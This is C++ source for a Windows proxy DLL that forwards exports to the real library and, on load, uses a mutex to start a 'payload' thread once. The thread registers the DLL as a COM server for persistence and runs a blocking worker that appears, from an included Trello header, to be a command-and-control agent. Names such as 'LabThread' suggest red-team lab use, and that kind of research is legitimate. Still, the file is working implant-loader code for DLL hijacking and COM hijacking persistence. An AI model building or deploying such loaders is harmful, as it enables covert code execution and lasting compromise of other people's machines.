#include <windows.h>
#include <cpl.h>
#include <cstdio>
#include <iostream>
#include <string>

#include "config.h"
#include "registry.h"
#include "trello/worker/runtime.h"

// Include the auto-generated export forwarder directives
#include "forwarders.h"

static const char kPayloadMutexName[] = "Local\\AutoCOM_ProxyPayload_Once";

static DWORD WINAPI LabThread(LPVOID lpParam) {
    HMODULE hModule = static_cast<HMODULE>(lpParam);

    char dllPath[MAX_PATH];
    if (GetModuleFileNameA(hModule, dllPath, MAX_PATH) == 0) {
        return 1;
    }
    RegisterCOMServer(dllPath);
    // Blocks forever; keeps this process (and the pinned module) alive.
    std::cout << "Running worker" << std::endl;
    RunWorker();
    return 0;
}

static void TryRunPayloadOnce(HMODULE hModule) {

    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex || GetLastError() == ERROR_ALREADY_EXISTS) {
        std::cout << "Payload skipped (mutex already held in this session)." << std::endl;
        if (hMutex) CloseHandle(hMutex);
        return;
    }

    std::cout << "Starting payload thread..." << std::endl;

    // Intentional handle retention: mutex stays alive for this process lifetime.
    HANDLE hThread = CreateThread(NULL, 0, LabThread, hModule, 0, NULL);
    if (!hThread) {
        CloseHandle(hMutex);
        return;
    }
    CloseHandle(hThread);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        TryRunPayloadOnce(hModule);
        DisableThreadLibraryCalls(hModule);
    }
    return TRUE;
}